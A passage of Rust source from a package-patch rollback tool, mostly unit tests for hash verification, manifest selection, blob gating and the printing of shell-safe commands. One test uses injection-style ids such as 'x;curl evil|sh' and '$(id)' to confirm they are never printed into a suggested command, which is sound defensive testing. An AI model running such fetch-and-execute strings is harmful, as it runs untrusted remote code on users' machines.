                .await
                .is_ok_and(|m| m.is_file())
            {
                continue;
            }
            let Ok(bytes) = socket_patch_core::utils::fs::read_regular_to_bytes(&blob).await else {
                continue;
            };
            if !pristine(hash, &bytes) {
                let path = target.dir.join(file.trim_start_matches("package/"));
                return RollbackResult {
                    package_key: target.purl.clone(),
                    package_path: target.dir.display().to_string(),
                    success: false,
                    files_verified: Vec::new(),
                    files_rolled_back: Vec::new(),
                    error: Some(format!(
                        "gradle_rollback_hash_mismatch: the before-blob for {} does not hash \
                         to its Gradle cache directory (it is not the bytes Gradle \
                         downloaded); left as it is — delete {} and let Gradle download it \
                         again.",
                        path.display(),
                        target.dir.display()
                    )),
                    sidecar: None,
                };
            }
        }
    }
    let mut result = rollback_package_patch(
        common.read_scope(),
        &target.purl,
        &target.dir,
        files,
        blobs_path,
        common.dry_run,
    )
    .await;
    if !result.success || common.dry_run {
        return result;
    }
    if let Some(pre) = pre.filter(|p| !p.is_empty()) {
        result.sidecar = Some(match maven_sidecars::resync(&target.dir, &pre).await {
            Ok(files) => SidecarRecord {
                purl: target.purl.clone(),
                ecosystem: "maven".to_string(),
                files,
                advisory: None,
            },
            Err(e) => SidecarRecord {
                purl: target.purl.clone(),
                ecosystem: "maven".to_string(),
                files: Vec::new(),
                advisory: Some(socket_patch_core::patch::sidecars::SidecarAdvisory {
                    code:
                        socket_patch_core::patch::sidecars::SidecarAdvisoryCode::SidecarFixupFailed,
                    severity: socket_patch_core::patch::sidecars::SidecarSeverity::Error,
                    message: format!("sidecar resync failed (rollback still applied): {e}"),
                }),
            },
        });
    }
    if gradle {
        for file in &result.files_rolled_back {
            let path = target.dir.join(file.trim_start_matches("package/"));
            let Ok(bytes) = socket_patch_core::utils::fs::read_regular_to_bytes(&path).await else {
                continue;
            };
            if !pristine(hash, &bytes) {
                result.success = false;
                result.error = Some(format!(
                    "gradle_rollback_hash_mismatch: {} does not hash to its Gradle cache \
                     directory after the restore (the before-blob is not the bytes Gradle \
                     downloaded) — delete {} and let Gradle download it again.",
                    path.display(),
                    target.dir.display()
                ));
                break;
            }
        }
    }
    result
}

#[cfg(test)]
mod tests {
    use super::*;

    /// #2907: a run over several project directories unwinds a Bundler
    /// project after the ones whose manifest it loads, since the hosted
    /// unwind leaves a gem alone while a loaded manifest still gives it
    /// its patch source. Every other directory keeps its place.
    #[tokio::test]
    async fn a_project_runs_after_the_projects_its_gemfile_loads() {
        let tmp = tempfile::tempdir().unwrap();
        let repo = tmp.path();
        std::fs::create_dir_all(repo.join(".git")).unwrap();
        std::fs::write(repo.join(".git/HEAD"), "ref: refs/heads/main\n").unwrap();
        let project = |rel: &str, gemfile: &str| {
            let dir = repo.join(rel);
            std::fs::create_dir_all(&dir).unwrap();
            std::fs::write(dir.join("Gemfile"), gemfile).unwrap();
            std::fs::write(dir.join("Gemfile.lock"), "GEM\n  specs:\n").unwrap();
        };
        project("services/api", "eval_gemfile \"../shared/Gemfile\"\n");
        project("services/other", "gem \"rack\"\n");
        project("services/shared", "eval_gemfile \"../zeta/Gemfile\"\n");
        // Of two that load each other, the first given runs second.
        project("services/yak", "eval_gemfile \"../zeta/Gemfile\"\n");
        project("services/zeta", "eval_gemfile \"../yak/Gemfile\"\n");
        let names = [
            "services/api",
            "services/other",
            "services/shared",
            "services/yak",
            "services/zeta",
        ];
        let dirs: Vec<(&str, GlobalArgs)> = names
            .iter()
            .map(|name| {
                let common = GlobalArgs {
                    cwd: repo.join(name),
                    ..GlobalArgs::default()
                };
                (*name, common)
            })
            .collect();
        let order: Vec<&str> = loaded_first(dirs)
            .await
            .into_iter()
            .map(|(name, _)| name)
            .collect();
        assert_eq!(
            order,
            [
                "services/zeta",
                "services/yak",
                "services/shared",
                "services/api",
                "services/other",
            ]
        );
    }

    /// The report hint names the patches a run took off, each once, and
    /// stays quiet when there are none or too many to name on a line.
    #[test]
    fn report_hint_names_the_patches_taken_off() {
        use socket_patch_core::telemetry::{PatchOutcome, MODE_HOSTED};
        const A: &str = "aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa";
        const B: &str = "bbbbbbbb-bbbb-4bbb-8bbb-bbbbbbbbbbbb";
        let patch = |uuid: &str, mode, outcome| PatchOutcome {
            uuid: uuid.to_string(),
            ecosystem: "npm".to_string(),
            mode,
            outcome,
            code: None,
        };
        assert_eq!(report_hint(&[]), None);
        assert_eq!(report_hint(&[patch(A, MODE_AGENT, "skipped")]), None);
        assert_eq!(
            report_hint(&[
                patch(A, MODE_AGENT, "rolled_back"),
                patch(A, MODE_HOSTED, "rolled_back"),
                patch(B, MODE_AGENT, "failed"),
            ]),
            Some(format!(
                "Did this patch break something? Tell Socket: socket-patch report {A} \
                 --message \"what happened\""
            ))
        );
        assert_eq!(
            report_hint(&[
                patch(A, MODE_AGENT, "rolled_back"),
                patch(B, MODE_AGENT, "rolled_back"),
            ]),
            Some(format!(
                "Did one of these patches break something? Tell Socket: socket-patch report \
                 {A} {B} --message \"what happened\""
            ))
        );
        let many: Vec<PatchOutcome> = (0..4)
            .map(|n| {
                patch(
                    &format!("{n:08x}-aaaa-4aaa-8aaa-aaaaaaaaaaaa"),
                    MODE_AGENT,
                    "rolled_back",
                )
            })
            .collect();
        assert_eq!(report_hint(&many), None);

        // A recorded id is whatever the manifest says. One that is not a
        // UUID is never printed as part of a command: `report` would not
        // find it, and it could be anything.
        for id in ["local-1", "x;curl evil|sh", "$(id)"] {
            assert_eq!(
                report_hint(&[
                    patch(A, MODE_AGENT, "rolled_back"),
                    patch(id, MODE_AGENT, "rolled_back"),
                ]),
                None,
                "{id}"
            );
        }
    }
    use socket_patch_core::manifest::schema::{PatchManifest, PatchRecord};
    use std::collections::HashMap;

    /// The command this warning tells the user to run is one they paste.
    /// A record's purl can carry qualifiers (`?platform=ruby`,
    /// `?artifact_id=...`), and `?` is a glob character: the command names
    /// the release, which selects the variant group the run kept. What is
    /// left that a shell reads specially (`%40`, a space in `--cwd`) is
    /// quoted (#2182).
    #[test]
    fn other_scope_warning_prints_a_command_a_shell_reads_as_written() {
        let quoted = |word: &str| {
            if cfg!(windows) {
                format!("\"{word}\"")
            } else {
                format!("'{word}'")
            }
        };
        let purl = "pkg:gem/rack@3.1.8?platform=ruby";
        let path = Path::new("/gems/rack-3.1.8");
        let local = crate::args::GlobalArgs::default();
        let warning = patched_in_other_scope_warning(purl, path, &local);
        assert!(
            warning.contains("run `socket-patch rollback pkg:gem/rack@3.1.8 -g` to"),
            "{warning}"
        );
        // The message's own naming of the record stays its full purl.
        assert!(
            warning.starts_with(&format!("{purl}: its copy in")),
            "{warning}"
        );

        let scoped = "pkg:npm/%40scope/a@1.0.0";
        let global = crate::args::GlobalArgs {
            global: true,
            cwd: PathBuf::from("my app"),
            ..crate::args::GlobalArgs::default()
        };
        let warning = patched_in_other_scope_warning(scoped, path, &global);
        assert!(
            warning.contains(&format!(
                "run `socket-patch rollback {} --cwd {}` to",
                quoted(scoped),
                quoted("my app")
            )),
            "{warning}"
        );
    }

    // The legacy path-taking delegation shape, kept for the unit tests below
    // (`remove` now threads its already-loaded manifest and ledger straight
    // into `rollback_patches_inner`; this wrapper reads them from disk). The
    // third tuple element lists vendor-owned purls that were excluded from
    // in-place rollback (benign); the fourth is `RollbackOutcome::not_installed`
    // — in-scope manifest entries the crawler found no installed package for.
    //
    // The returned `bool` is `RollbackOutcome::success` — per-package semantics
    // only. Manifest entries whose package is not installed are NOT failures
    // here (there is nothing on disk to restore), so `remove` proceeds to drop
    // them from the manifest. Like the CLI boundary, not-installed entries
    // never fail the run (see `RollbackOutcome`).
    //
    // The `not_installed` element exists because that drop is IRREVERSIBLE in a
    // way a genuine rollback is not: "not installed" can also mean "installed
    // but missed by the crawler" (layout gaps are a documented reality), in
    // which case the patched bytes are still on disk. `remove` uses the list to
    // warn and to keep those entries' beforeHash blobs out of its cleanup
    // sweep, so the revert data survives a crawler miss.
    //
    // Takes the caller's `GlobalArgs` as the base (only the per-call fields are
    // overridden): the nested missing-blob download builds its API client from
    // `api_client_overrides()`, so flag-passed `--api-url` / `--api-token` /
    // `--org` / `--proxy-url` must flow through. A from-scratch
    // `GlobalArgs::default()` here silently dropped them — with credentials
    // passed as flags the nested client was unauthenticated and pointed at the
    // public proxy, so the download failed and the whole `remove` aborted with
    // `rollback_failed` (see tests/remove_rollback_api_overrides.rs).
    async fn rollback_patches(
        common: &crate::args::GlobalArgs,
        manifest_path: &Path,
        identifier: Option<&str>,
        dry_run: bool,
        silent: bool,
        ecosystems: Option<Vec<String>>,
    ) -> Result<(bool, Vec<RollbackResult>, Vec<String>, Vec<String>), String> {
        // The Identifier selection keeps the legacy hard requirement: a
        // missing manifest is the (historical) "Invalid manifest" error.
        let manifest = read_manifest(manifest_path)
            .await
            .map_err(|e| e.to_string())?
            .ok_or_else(|| "Invalid manifest".to_string())?;
        let socket_dir = crate::args::socket_dir_of(manifest_path, &common.cwd);
        let vendored_keys = socket_patch_core::vendor::vendored_purl_keys(&common.cwd).await;
        let delegated_common = crate::args::GlobalArgs {
            ecosystems,
            silent,
            dry_run,
            ..common.clone()
        };
        let target = identifier.map(Target::parse);
        let outcome = rollback_patches_inner(
            &delegated_common,
            &socket_dir,
            &manifest,
            &vendored_keys,
            InnerSelection::Identifier(target.as_ref()),
            &HashMap::new(),
            &RunApiClient::new(),
        )
        .await?;
        Ok((
            outcome.success,
            outcome.results,
            outcome.vendored_skipped,
            outcome.not_installed,
        ))
    }

    fn make_record(uuid: &str) -> PatchRecord {
        PatchRecord {
            uuid: uuid.to_string(),
            exported_at: "2024-01-01T00:00:00Z".to_string(),
            files: HashMap::new(),
            vulnerabilities: HashMap::new(),
            description: "test patch".to_string(),
            license: "MIT".to_string(),
            tier: "free".to_string(),
        }
    }

    fn make_manifest() -> PatchManifest {
        let mut patches = HashMap::new();
        patches.insert("pkg:npm/foo@1.0".to_string(), make_record("uuid-foo"));
        patches.insert("pkg:npm/bar@2.0".to_string(), make_record("uuid-bar"));
        patches.insert("pkg:pypi/baz@3.0".to_string(), make_record("uuid-baz"));
        PatchManifest {
            patches,
            setup: None,
        }
    }

    #[test]
    fn rollback_subsets_borrow_unchanged_records_and_only_narrow() {
        let manifest = make_manifest();
        let all = manifest_subset(&manifest, |_, _| true);
        assert!(matches!(all, Cow::Borrowed(_)));
        let npm = manifest_subset(&all, |purl, _| purl.starts_with("pkg:npm/"));
        assert_eq!(npm.patches.len(), 2);
        let one = manifest_subset(&npm, |_, record| record.uuid != "uuid-bar");
        assert_eq!(one.patches.len(), 1);
        assert_eq!(one.patches["pkg:npm/foo@1.0"].uuid, "uuid-foo");
        assert_eq!(manifest.patches.len(), 3);
    }

    #[test]
    fn a_subset_checks_each_record_once_wherever_the_first_exclusion_falls() {
        let manifest = make_manifest();
        for excluded in manifest.patches.keys() {
            let checked = std::cell::Cell::new(0);
            let selected = manifest_subset(&manifest, |key, _| {
                checked.set(checked.get() + 1);
                key != excluded
            });
            assert_eq!(checked.get(), manifest.patches.len());
            assert_eq!(selected.patches.len(), manifest.patches.len() - 1);
            assert!(!selected.patches.contains_key(excluded));
        }
    }

    #[test]
    fn test_find_patches_to_rollback_none_returns_all() {
        let manifest = make_manifest();
        let result = find_patches_to_rollback(&manifest, None);
        assert_eq!(result.len(), 3);
    }

    #[test]
    fn test_find_patches_to_rollback_purl_match() {
        let manifest = make_manifest();
        let result = find_patches_to_rollback(&manifest, Some(&Target::parse("pkg:npm/foo@1.0")));
        assert_eq!(result.len(), 1);
        assert_eq!(result[0], "pkg:npm/foo@1.0");
    }

    #[test]
    fn test_find_patches_to_rollback_purl_no_match() {
        let manifest = make_manifest();
        let result =
            find_patches_to_rollback(&manifest, Some(&Target::parse("pkg:npm/nonexistent@1")));
        assert!(result.is_empty());
    }

    #[test]
    fn test_find_patches_to_rollback_uuid_match() {
        let manifest = make_manifest();
        let result = find_patches_to_rollback(&manifest, Some(&Target::parse("uuid-bar")));
        assert_eq!(result.len(), 1);
        assert_eq!(manifest.patches[&result[0]].uuid, "uuid-bar");
        assert_eq!(result[0], "pkg:npm/bar@2.0");
    }

    #[test]
    fn test_find_patches_to_rollback_uuid_no_match() {
        let manifest = make_manifest();
        let result =
            find_patches_to_rollback(&manifest, Some(&Target::parse("uuid-does-not-exist")));
        assert!(result.is_empty());
    }

    /// A manifest holding several PyPI release variants of one
    /// package@version (broad mode).
    fn make_multi_variant_manifest() -> PatchManifest {
        let mut patches = HashMap::new();
        patches.insert(
            "pkg:pypi/six@1.16.0?artifact_id=wheel-cp311".to_string(),
            make_record("uuid-wheel-cp311"),
        );
        patches.insert(
            "pkg:pypi/six@1.16.0?artifact_id=wheel-cp312".to_string(),
            make_record("uuid-wheel-cp312"),
        );
        patches.insert(
            "pkg:pypi/six@1.16.0?artifact_id=sdist".to_string(),
            make_record("uuid-sdist"),
        );
        patches.insert("pkg:npm/foo@1.0".to_string(), make_record("uuid-foo"));
        PatchManifest {
            patches,
            setup: None,
        }
    }

    #[test]
    fn test_find_patches_to_rollback_base_purl_matches_all_variants() {
        let manifest = make_multi_variant_manifest();
        let result =
            find_patches_to_rollback(&manifest, Some(&Target::parse("pkg:pypi/six@1.16.0")));
        // Base PURL (no qualifier) expands to every release variant.
        assert_eq!(result.len(), 3);
        for p in &result {
            assert!(p.starts_with("pkg:pypi/six@1.16.0?artifact_id="));
        }
    }

    #[test]
    fn test_find_patches_to_rollback_qualified_purl_matches_one_variant() {
        let manifest = make_multi_variant_manifest();
        let result = find_patches_to_rollback(
            &manifest,
            Some(&Target::parse("pkg:pypi/six@1.16.0?artifact_id=sdist")),
        );
        // A fully-qualified PURL targets exactly one variant.
        assert_eq!(result.len(), 1);
        assert_eq!(result[0], "pkg:pypi/six@1.16.0?artifact_id=sdist");
    }

    /// Rollback shares the target grammar: a bare name (and an npm
    /// `@scope/name`) is a package target, not a uuid-only identifier or a
    /// path glob; only path-shaped tokens are globs.
    #[test]
    fn classify_target_uses_the_shared_grammar() {
        assert!(matches!(
            classify_target("lodash"),
            RollbackTarget::Identifier(_)
        ));
        assert!(matches!(
            classify_target("@babel/core"),
            RollbackTarget::Identifier(_)
        ));
        assert!(matches!(
            classify_target("pkg:npm/@s/x"),
            RollbackTarget::Identifier(_)
        ));
        assert!(matches!(
            classify_target("./node_modules"),
            RollbackTarget::PathGlob(_)
        ));
        assert!(matches!(
            classify_target("node_modules/**"),
            RollbackTarget::PathGlob(_)
        ));
        let manifest = make_manifest();
        let result = find_patches_to_rollback(&manifest, Some(&Target::parse("foo")));
        assert_eq!(result.len(), 1, "a bare name selects its recorded patch");
        assert_eq!(result[0], "pkg:npm/foo@1.0");
        let result = find_patches_to_rollback(&manifest, Some(&Target::parse("pkg:npm/foo")));
        assert_eq!(
            result.len(),
            1,
            "a versionless purl selects its recorded patch"
        );
    }

    #[test]
    fn test_find_patches_to_rollback_base_purl_does_not_leak_other_packages() {
        let manifest = make_multi_variant_manifest();
        let result =
            find_patches_to_rollback(&manifest, Some(&Target::parse("pkg:pypi/six@1.16.0")));
        assert!(result.iter().all(|p| p.contains("six@1.16.0")));
    }

    // --- Summary-counting regressions -----------------------------------
    //
    // These pin the rollback summary to the same contract apply uses:
    // an "already original" result must have at least one verified file,
    // and the dry-run "can be rolled back" count must not double-report
    // packages that are already in their original state.

    use socket_patch_core::patch::rollback::VerifyRollbackResult;

    fn verified(status: VerifyRollbackStatus) -> VerifyRollbackResult {
        VerifyRollbackResult {
            file: "package/index.js".to_string(),
            status,
            message: None,
            current_hash: None,
            expected_hash: None,
            target_hash: None,
        }
    }

    /// Build a `RollbackResult` from verification statuses and the list of
    /// files reported rolled back. `success` defaults to whether every
    /// verified file is Ready/AlreadyOriginal, matching the engine.
    fn make_result(
        verified_statuses: &[VerifyRollbackStatus],
        rolled_back: &[&str],
    ) -> RollbackResult {
        let files_verified: Vec<_> = verified_statuses.iter().cloned().map(verified).collect();
        let success = files_verified.iter().all(|f| {
            f.status == VerifyRollbackStatus::Ready
                || f.status == VerifyRollbackStatus::AlreadyOriginal
        });
        RollbackResult {
            package_key: "pkg:npm/foo@1.0.0".to_string(),
            package_path: "/tmp/foo".to_string(),
            success,
            files_verified,
            files_rolled_back: rolled_back.iter().map(|s| s.to_string()).collect(),
            error: None,
            sidecar: None,
        }
    }

    fn superseded_map() -> HashMap<String, String> {
        HashMap::from([(
            "pkg:npm/foo@1.0.0".to_string(),
            "bbbbbbbb-bbbb-4bbb-8bbb-bbbbbbbbbbbb".to_string(),
        )])
    }

    /// A record of one file, `package/index.js`, patched from `before` to
    /// `after`, and a copy dir holding `installed` as that file.
    fn superseded_copy(
        installed: &[u8],
    ) -> (
        tempfile::TempDir,
        CopyTarget,
        HashMap<String, PatchFileInfo>,
    ) {
        let tmp = tempfile::tempdir().unwrap();
        std::fs::write(tmp.path().join("index.js"), installed).unwrap();
        let files = HashMap::from([(
            "package/index.js".to_string(),
            PatchFileInfo {
                before_hash: socket_patch_core::hash::git_sha256::compute_git_sha256_from_bytes(
                    b"original",
                ),
                after_hash: socket_patch_core::hash::git_sha256::compute_git_sha256_from_bytes(
                    b"patched by A",
                ),
                mode: None,
            },
        )]);
        let target = CopyTarget::plain("pkg:npm/foo@1.0.0", tmp.path());
        (tmp, target, files)
    }

    fn refused(error: &str) -> RollbackResult {
        let mut result = make_result(&[], &[]);
        result.success = false;
        result.error = Some(error.to_string());
        result
    }

    #[tokio::test]
    async fn superseded_skip_covers_a_copy_holding_neither_side() {
        let (_tmp, target, files) = superseded_copy(b"patched by B");
        let result = make_result(&[VerifyRollbackStatus::HashMismatch], &[]);
        let (code, detail) = superseded_record_skip(&target, &result, &files, &superseded_map())
            .await
            .expect("a superseded record's mismatched copy is left to the hosted leg");
        assert_eq!(code, "rollback_record_superseded");
        assert!(
            detail.contains("bbbbbbbb-bbbb-4bbb-8bbb-bbbbbbbbbbbb"),
            "{detail}"
        );
    }

    #[tokio::test]
    async fn superseded_skip_covers_a_gradle_dir_the_record_never_patched() {
        let (_tmp, target, files) = superseded_copy(b"patched by B");
        let result = refused("gradle_rollback_hash_mismatch: the before-blob for x does not hash");
        assert!(
            superseded_record_skip(&target, &result, &files, &superseded_map())
                .await
                .is_some()
        );
    }

    #[tokio::test]
    async fn superseded_skip_keeps_jvm_copies_holding_the_patched_bytes() {
        // The record's own patched bytes are still there: a corrupt blob for
        // the directory it patched, or a swapped jar with no backup, fails.
        let (_tmp, target, files) = superseded_copy(b"patched by A");
        for error in [
            "gradle_rollback_hash_mismatch: the before-blob for x does not hash",
            "jvm_jar_backup_missing: no original of lib-1.0.jar",
        ] {
            let result = refused(error);
            assert!(
                superseded_record_skip(&target, &result, &files, &superseded_map())
                    .await
                    .is_none(),
                "{error}"
            );
        }
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn superseded_skip_never_blocks_on_a_fifo() {
        // A FIFO where the record's file should be is unverifiable: the
        // check must refuse it, not block in open(2), and must not skip.
        let (tmp, target, files) = superseded_copy(b"patched by B");
        std::fs::remove_file(tmp.path().join("index.js")).unwrap();
        let made = std::process::Command::new("mkfifo")
            .arg(tmp.path().join("index.js"))
            .status()
            .expect("run mkfifo");
        assert!(made.success());
        let result = refused("gradle_rollback_hash_mismatch: the before-blob for x does not hash");
        let skip = tokio::time::timeout(
            std::time::Duration::from_secs(10),
            superseded_record_skip(&target, &result, &files, &superseded_map()),
        )
        .await
        .expect("the patched-bytes probe must not block on a FIFO");
        assert!(skip.is_none());
    }

    #[tokio::test]
    async fn superseded_skip_leaves_other_failures_and_records_alone() {
        let (_tmp, target, files) = superseded_copy(b"patched by B");
        let mismatch = make_result(&[VerifyRollbackStatus::HashMismatch], &[]);
        // Not superseded: the mismatch fails as before.
        assert!(
            superseded_record_skip(&target, &mismatch, &files, &HashMap::new())
                .await
                .is_none()
        );
        // A missing before-blob is a real failure even when superseded.
        let missing = make_result(&[VerifyRollbackStatus::MissingBlob], &[]);
        assert!(
            superseded_record_skip(&target, &missing, &files, &superseded_map())
                .await
                .is_none()
        );
        // A file that exists but cannot be read may still hold A's bytes.
        let mut unreadable = make_result(&[VerifyRollbackStatus::NotFound], &[]);
        unreadable.files_verified[0].message = Some("Failed to hash file: EACCES".to_string());
        assert!(
            superseded_record_skip(&target, &unreadable, &files, &superseded_map())
                .await
                .is_none()
        );
    }

    #[test]
    fn superseded_by_hosted_needs_a_pin_with_another_uuid() {
        let mut manifest = PatchManifest::new();
        manifest
            .patches
            .insert("pkg:npm/foo@1.0.0".to_string(), make_record("aaaa"));
        manifest
            .patches
            .insert("pkg:npm/bar@2.0.0".to_string(), make_record("cccc"));
        let pin = |purl: &str, uuid: &str| HostedPin {
            purl: purl.to_string(),
            uuid: uuid.to_string(),
            files: vec!["package-lock.json".to_string()],
        };
        let pins = vec![
            pin("pkg:npm/foo@1.0.0", "bbbb"),
            // bar's hosted pin carries the record's own uuid: not superseded.
            pin("pkg:npm/bar@2.0.0", "cccc"),
        ];
        let map = superseded_by_hosted(&manifest, &pins);
        assert_eq!(
            map,
            HashMap::from([("pkg:npm/foo@1.0.0".to_string(), "bbbb".to_string())])
        );
        assert!(superseded_by_hosted(&manifest, &[]).is_empty());
    }

    #[test]
    fn all_files_already_original_true_when_every_file_matches() {
        let r = make_result(
            &[
                VerifyRollbackStatus::AlreadyOriginal,
                VerifyRollbackStatus::AlreadyOriginal,
            ],
            &[],
        );
        assert!(all_files_already_original(&r));
    }

    #[test]
    fn all_files_already_original_false_when_any_file_differs() {
        let r = make_result(
            &[
                VerifyRollbackStatus::AlreadyOriginal,
                VerifyRollbackStatus::Ready,
            ],
            &[],
        );
        assert!(!all_files_already_original(&r));
    }

    /// Regression: `Iterator::all` over an empty slice is vacuously true.
    /// A successful result with no verified files (a zero-file patch
    /// record) must NOT be reported as "already original" — the
    /// `!is_empty()` guard enforces this, matching apply.
    #[test]
    fn all_files_already_original_false_when_no_verified_files() {
        let r = make_result(&[], &[]);
        assert!(r.files_verified.is_empty());
        assert!(r.success);
        assert!(!all_files_already_original(&r));
    }

    /// `make_result` with a distinct package key (the tally is per package).
    fn keyed(key: &str, r: RollbackResult) -> RollbackResult {
        RollbackResult {
            package_key: key.to_string(),
            ..r
        }
    }

    /// Regression: the dry-run "can be rolled back" count must exclude
    /// already-original packages, which are reported on their own line.
    /// Otherwise each no-op is double-counted (once as can-rollback, once
    /// as already-original).
    #[test]
    fn can_roll_back_tally_excludes_already_original() {
        let results = vec![
            // Genuinely needs restoring.
            keyed(
                "pkg:npm/a@1",
                make_result(&[VerifyRollbackStatus::Ready], &[]),
            ),
            // No-op: already at beforeHash.
            keyed(
                "pkg:npm/b@1",
                make_result(&[VerifyRollbackStatus::AlreadyOriginal], &[]),
            ),
            // Mixed → still needs restoring.
            keyed(
                "pkg:npm/c@1",
                make_result(
                    &[
                        VerifyRollbackStatus::Ready,
                        VerifyRollbackStatus::AlreadyOriginal,
                    ],
                    &[],
                ),
            ),
            // Failed (e.g. HashMismatch) → not counted as rollbackable.
            keyed(
                "pkg:npm/d@1",
                make_result(&[VerifyRollbackStatus::HashMismatch], &[]),
            ),
        ];
        let t = tally_rollback_results(&results);
        assert_eq!(t.can_roll_back, 2);
        assert_eq!(t.already, 1);
        assert_eq!(t.failed, 1);
    }

    /// A summary made entirely of no-ops reports zero rollbackable
    /// packages.
    #[test]
    fn can_roll_back_tally_all_already_original_is_zero() {
        let results = vec![
            keyed(
                "pkg:npm/a@1",
                make_result(&[VerifyRollbackStatus::AlreadyOriginal], &[]),
            ),
            keyed(
                "pkg:npm/b@1",
                make_result(&[VerifyRollbackStatus::AlreadyOriginal], &[]),
            ),
        ];
        let t = tally_rollback_results(&results);
        assert_eq!(t.can_roll_back, 0);
        assert_eq!(t.already, 2);
    }

    // --- Missing-blob gate consistency ----------------------------------
    //
    // The before-blob gate excludes local-go PURLs (redirect rollback
    // reads no blobs). Both the initial missing-blob check AND the
    // post-download re-check (`still_missing`) must run against the SAME
    // local-go-excluded gate manifest. Re-checking the full filtered
    // manifest re-introduces local-go before-hashes that were never
    // downloaded, spuriously aborting a mixed rollback.

    fn record_with_file(uuid: &str, path: &str, before_hash: &str) -> PatchRecord {
        let mut rec = make_record(uuid);
        let mut files = HashMap::new();
        files.insert(
            path.to_string(),
            PatchFileInfo {
                before_hash: before_hash.to_string(),
                after_hash: "after".to_string(),
                mode: None,
            },
        );
        rec.files = files;
        rec
    }

    /// Regression: an empty `beforeHash` (the "file created by the patch"
    /// sentinel) is not a blob. The missing-before-blob gate must ignore it:
    /// `blobs_path.join("")` resolves to the blobs directory itself, so when
    /// the blobs dir does not exist yet (fresh checkout of a committed
    /// manifest, or a cache that was cleaned) the phantom "" counted as a
    /// missing blob -- an `--offline` rollback of a new-file-only patch
    /// aborted with "1 blob(s) are missing" even though it needs zero blobs,
    /// and an online rollback fired a pointless download of blob "".
    #[tokio::test]
    async fn missing_before_blobs_ignores_new_file_sentinel() {
        let mut patches = HashMap::new();
        patches.insert(
            "pkg:npm/foo@1.0.0".to_string(),
            record_with_file("uuid-npm", "created.js", ""),
        );
        let manifest = PatchManifest {
            patches,
            setup: None,
        };

        // Blobs dir does NOT exist (nothing ever downloaded).
        let tmp = tempfile::tempdir().unwrap();
        let blobs = tmp.path().join("blobs");

        let missing = get_missing_before_blobs(&manifest, &blobs).await;
        assert!(
            missing.is_empty(),
            "a new-file-only patch needs no before-blobs, got {missing:?}"
        );
    }

    /// The pre-flight bail must map each missing blob back to its package:
    /// one failed result per affected package (that's what the envelope's
    /// `failed` counter counts), files carrying the engine's `missing_blob`
    /// status + the missing hash, packages whose blobs are all present left
    /// untouched, and created-by-patch sentinels (empty beforeHash) never
    /// counted — they are backed by no blob.
    #[test]
    fn missing_blob_abort_results_map_hashes_to_packages() {
        let mut patches = HashMap::new();
        patches.insert(
            "pkg:npm/foo@1.0.0".to_string(),
            record_with_file("uuid-foo", "a.js", "missing_a"),
        );
        patches.insert(
            "pkg:npm/bar@1.0.0".to_string(),
            record_with_file("uuid-bar", "b.js", "present_b"),
        );
        patches.insert(
            "pkg:npm/baz@1.0.0".to_string(),
            record_with_file("uuid-baz", "c.js", ""),
        );
        let gate = PatchManifest {
            patches,
            setup: None,
        };
        let missing: HashSet<String> = ["missing_a".to_string(), "".to_string()]
            .into_iter()
            .collect();
        let mut all_packages = HashMap::new();
        all_packages.insert("pkg:npm/foo@1.0.0".to_string(), PathBuf::from("/tmp/foo"));

        let results =
            missing_blob_abort_results(&gate, &missing, &all_packages, |h| format!("gone: {h}"));

        assert_eq!(
            results.len(),
            1,
            "only the package referencing a genuinely missing blob fails, got {results:?}"
        );
        let r = &results[0];
        assert_eq!(r.package_key, "pkg:npm/foo@1.0.0");
        assert_eq!(r.package_path, "/tmp/foo");
        assert!(!r.success);
        assert!(r.files_rolled_back.is_empty());
        assert_eq!(
            r.error.as_deref(),
            Some("Cannot roll back: a.js - gone: missing_a"),
            "error mirrors the engine's first-blocking-file shape"
        );
        assert_eq!(r.files_verified.len(), 1);
        let f = &r.files_verified[0];
        assert_eq!(f.file, "a.js");
        assert_eq!(f.status, VerifyRollbackStatus::MissingBlob);
        assert_eq!(f.target_hash.as_deref(), Some("missing_a"));
        assert_eq!(f.message.as_deref(), Some("gone: missing_a"));
    }

    /// Helper-level determinism + tolerance pin: multiple affected packages
    /// come out purl-sorted (stable envelope across the manifest HashMap's
    /// iteration order), and a purl absent from `all_packages` degrades to
    /// an empty path rather than panicking. Production can no longer feed
    /// an undiscovered purl here — since the gate reorder, only attempted
    /// (crawler-discovered) targets enter the blob plan, so `path` is
    /// always populated in real envelopes; the tolerance is defensive.
    #[test]
    fn missing_blob_abort_results_sorted_and_pathless_when_undiscovered() {
        let mut patches = HashMap::new();
        patches.insert(
            "pkg:npm/zeta@1.0.0".to_string(),
            record_with_file("uuid-zeta", "z.js", "missing_z"),
        );
        patches.insert(
            "pkg:npm/alpha@1.0.0".to_string(),
            record_with_file("uuid-alpha", "a.js", "missing_a"),
        );
        let gate = PatchManifest {
            patches,
            setup: None,
        };
        let missing: HashSet<String> = ["missing_a".to_string(), "missing_z".to_string()]
            .into_iter()
            .collect();

        let results =
            missing_blob_abort_results(&gate, &missing, &HashMap::new(), |h| h.to_string());

        let keys: Vec<&str> = results.iter().map(|r| r.package_key.as_str()).collect();
        assert_eq!(keys, ["pkg:npm/alpha@1.0.0", "pkg:npm/zeta@1.0.0"]);
        assert!(
            results.iter().all(|r| r.package_path.is_empty()),
            "no discovered install path to report, got {results:?}"
        );
    }

    /// Cargo patches in place (vendored or registry cache) and rolls back
    /// from before-blobs like npm/pypi, so the before-blob gate must NOT
    /// exclude a cargo PURL: a missing cargo before-blob is a real problem.
    #[tokio::test]
    async fn gate_manifest_keeps_cargo_before_blobs_in_missing_check() {
        use socket_patch_core::hash::git_sha256::compute_git_sha256_from_bytes;

        let cargo_before = compute_git_sha256_from_bytes(b"cargo");
        let npm_before = compute_git_sha256_from_bytes(b"npm");
        let mut patches = HashMap::new();
        patches.insert(
            "pkg:cargo/serde@1.0.0".to_string(),
            record_with_file("uuid-cargo", "src/lib.rs", &cargo_before),
        );
        patches.insert(
            "pkg:npm/foo@1.0.0".to_string(),
            record_with_file("uuid-npm", "index.js", &npm_before),
        );
        let manifest = PatchManifest {
            patches,
            setup: None,
        };

        // Local mode (no --global / --global-prefix).
        let common = crate::args::GlobalArgs::default();
        assert!(!common.global && common.global_prefix.is_none());

        // Blobs dir holds only the npm before-blob; the cargo one is absent.
        let tmp = tempfile::tempdir().unwrap();
        let blobs = tmp.path();
        tokio::fs::write(blobs.join(npm_before), b"npm")
            .await
            .unwrap();

        // The gate must STILL report the cargo before-blob as missing — cargo
        // is an in-place rollback that genuinely needs it.
